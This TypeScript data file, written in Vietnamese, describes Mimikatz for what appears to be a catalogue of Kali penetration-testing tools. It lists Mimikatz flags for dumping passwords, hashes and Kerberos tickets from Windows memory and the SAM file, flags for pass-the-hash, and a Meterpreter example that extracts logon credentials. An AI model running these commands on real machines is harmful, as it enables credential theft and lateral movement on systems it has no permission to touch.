import type { KaliTool } from "../vulnerabilities";

export const mimikatzTool: KaliTool = {
  name: "Mimikatz",
  category: "Post Exploitation",
  description:
    "Công cụ hàng đầu để trích xuất plaintext passwords, hashes, PIN code và kerberos tickets từ bộ nhớ hệ thống Windows (LSASS).",
  usage: "Chạy trực tiếp trên Windows hoặc qua Meterpreter",
  flags: [
    { flag: "privilege::debug", desc: "Xin quyền debug system" },
    {
      flag: "sekurlsa::logonpasswords",
      desc: "Trích xuất password và hash từ bộ nhớ",
    },
    { flag: "lsadump::sam", desc: "Dump NTLM hash từ file SAM" },
    { flag: "sekurlsa::pth", desc: "Pass the Hash attack" },
  ],
  example: `# Từ phiên Meterpreter (khi đã lấy được shell Windows)
meterpreter > load kiwi
meterpreter > creds_all

# Hoặc chạy lệnh mimikatz trực tiếp
meterpreter > execute -f mimikatz.exe -i
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords`,
};
